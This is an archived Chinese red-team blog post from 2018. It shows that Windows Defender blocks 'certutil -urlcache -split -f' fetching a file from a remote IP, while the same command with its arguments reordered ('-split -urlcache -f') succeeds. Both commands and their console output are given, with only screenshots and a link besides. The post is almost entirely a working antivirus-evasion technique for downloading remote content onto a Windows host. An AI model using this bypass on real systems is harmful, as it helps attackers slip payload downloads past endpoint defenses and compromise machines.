---
title: certutil_bypassWindows Defender
author: Demon
blog_name: Demon
blog_url: https://www.ggsec.cn/
source_url: https://www.ggsec.cn/certutil.html
published_at: '2018-10-03'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- windows
- ATT&CK
summary: 参数拦截 <https://twitter.com/lampnout/status/1047122224581419009>
license: 版权归原作者所有
content_hash: sha256:f218ef55b3628e45d9ca735c91571862650787cc095fb12e7d8428ca2e9c4b9c
---

> **原文标题**：certutil_bypassWindows Defender
> **作者 / 博客**：Demon（[Demon](https://www.ggsec.cn/)）
> **原文链接**：<https://www.ggsec.cn/certutil.html>
> **发布日期**：2018-10-03 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/IMG_20181003_095413.jpg)

参数拦截

```stylus
C:\Users\demon>certutil -urlcache -split -f http://192.168.10.125/1.txt
拒绝访问。

C:\Users\demon>certutil  -split -urlcache -f http://192.168.10.125/1.txt
****  联机  ****
  0000  ...
  0016
CertUtil: -URLCache 命令成功完成。
```

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1538531958327.jpg)

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1538531971508.jpg)

<https://twitter.com/lampnout/status/1047122224581419009>
